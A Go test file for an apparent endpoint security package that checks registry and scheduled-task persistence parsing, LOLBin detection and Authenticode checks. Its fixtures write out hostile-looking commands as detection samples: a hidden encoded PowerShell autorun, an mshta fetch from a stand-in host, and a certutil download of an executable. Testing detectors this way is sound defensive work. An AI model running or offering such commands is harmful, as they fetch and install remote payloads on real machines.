package shield

import (
	"context"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

func TestPersistenceParsersAndLOLBinDetection(t *testing.T) {
	regRaw := `
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
    OneDrive    REG_SZ    "C:\Users\Test\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background
    EvilDrop    REG_SZ    powershell.exe -w hidden -enc JABhAD0AMQ==
`
	entries := ParseRegRunOutput("HKCU_RUN", regRaw)
	if len(entries) != 2 || entries[0].Name != "OneDrive" || entries[1].ExePath != "powershell.exe" {
		t.Fatalf("ParseRegRunOutput mismatch: %+v", entries)
	}
	susp, sev, reasons := EvaluateLOLBinAndRisk(entries[1].Command, entries[1].ExePath, "SIGNED")
	if !susp || sev != "HIGH" || len(reasons) < 2 {
		t.Fatalf("expected HIGH LOLBin detection on encoded powershell, got susp=%v sev=%s reasons=%v", susp, sev, reasons)
	}
	cleanSusp, cleanSev, _ := EvaluateLOLBinAndRisk(entries[0].Command, entries[0].ExePath, "SIGNED")
	if cleanSusp || cleanSev != "INFO" {
		t.Fatalf("expected clean signed OneDrive autorun, got susp=%v sev=%s", cleanSusp, cleanSev)
	}

	csvRaw := "\"HostName\",\"TaskName\",\"Next Run Time\",\"Status\",\"Logon Mode\",\"Last Run Time\",\"Last Result\",\"Author\",\"Task To Run\"\n" +
		"\"PC\",\"\\Microsoft\\Windows\\Wininet\\CacheTask\",\"N/A\",\"Ready\",\"Interactive\",\"N/A\",\"0\",\"Microsoft Corporation\",\"%windir%\\\\system32\\\\rundll32.exe PcaSvc.dll,Run\"\n" +
		"\"PC\",\"\\UpdaterEvil\",\"N/A\",\"Ready\",\"Interactive\",\"N/A\",\"0\",\"Unknown\",\"mshta.exe http://bad.example/a.hta\"\n"
	tasks := ParseSchtasksCSV(csvRaw)
	if len(tasks) != 1 || tasks[0].Name != `\UpdaterEvil` {
		t.Fatalf("ParseSchtasksCSV failed to filter clean MS task and catch LOLBin task: %+v", tasks)
	}
	suspTask, sevTask, _ := EvaluateLOLBinAndRisk(tasks[0].Command, tasks[0].ExePath, "UNSIGNED")
	if !suspTask || sevTask != "HIGH" {
		t.Fatalf("expected HIGH alert on mshta http task, got susp=%v sev=%s", suspTask, sevTask)
	}
}

func TestVerifyFileAuthenticodeWindowsAndInspectPersistence(t *testing.T) {
	if runtime.GOOS == "windows" {
		notepad := filepath.Join(os.Getenv("SystemRoot"), "System32", "notepad.exe")
		signed, st := VerifyFileAuthenticode(notepad)
		if !signed || st != "SIGNED" {
			t.Fatalf("expected System32 notepad.exe to verify SIGNED via WinVerifyTrust, got signed=%v status=%s", signed, st)
		}
	}
	tmpBin := filepath.Join(t.TempDir(), "unsigned_dropper.exe")
	if err := os.WriteFile(tmpBin, []byte("MZnotreal"), 0o600); err != nil {
		t.Fatal(err)
	}
	signedTmp, stTmp := VerifyFileAuthenticode(tmpBin)
	if signedTmp || (runtime.GOOS == "windows" && stTmp != "UNSIGNED" && stTmp != "UNTRUSTED") {
		t.Fatalf("expected unsigned temp binary to fail Authenticode, got signed=%v status=%s", signedTmp, stTmp)
	}

	s := NewEndpointShield(t.TempDir())
	s.OSName = "windows"
	s.Runner = func(_ context.Context, name string, args ...string) CmdResult {
		line := strings.ToLower(name + " " + strings.Join(args, " "))
		if strings.Contains(line, `hkcu\`) && strings.Contains(line, `\runonce`) {
			return CmdResult{Code: 0, Stdout: "    Dropper    REG_SZ    \"" + tmpBin + "\" --beacon\n"}
		}
		if strings.Contains(line, "schtasks") {
			return CmdResult{Code: 0, Stdout: "\"HostName\",\"TaskName\",\"Next Run Time\",\"Status\",\"Logon Mode\",\"Last Run Time\",\"Last Result\",\"Author\",\"Task To Run\"\n\"PC\",\"\\TestTask\",\"N/A\",\"Ready\",\"Interactive\",\"N/A\",\"0\",\"User\",\"cmd.exe /c certutil -urlcache -f http://1.2.3.4/x.exe\"\n"}
		}
		return CmdResult{Code: 0}
	}
	rep := s.InspectPersistence()
	if !rep.Available || rep.EntriesCount < 2 || rep.SuspiciousCount < 2 {
		t.Fatalf("expected mocked InspectPersistence to catch dropper + LOLBin task: %+v", rep)
	}
}
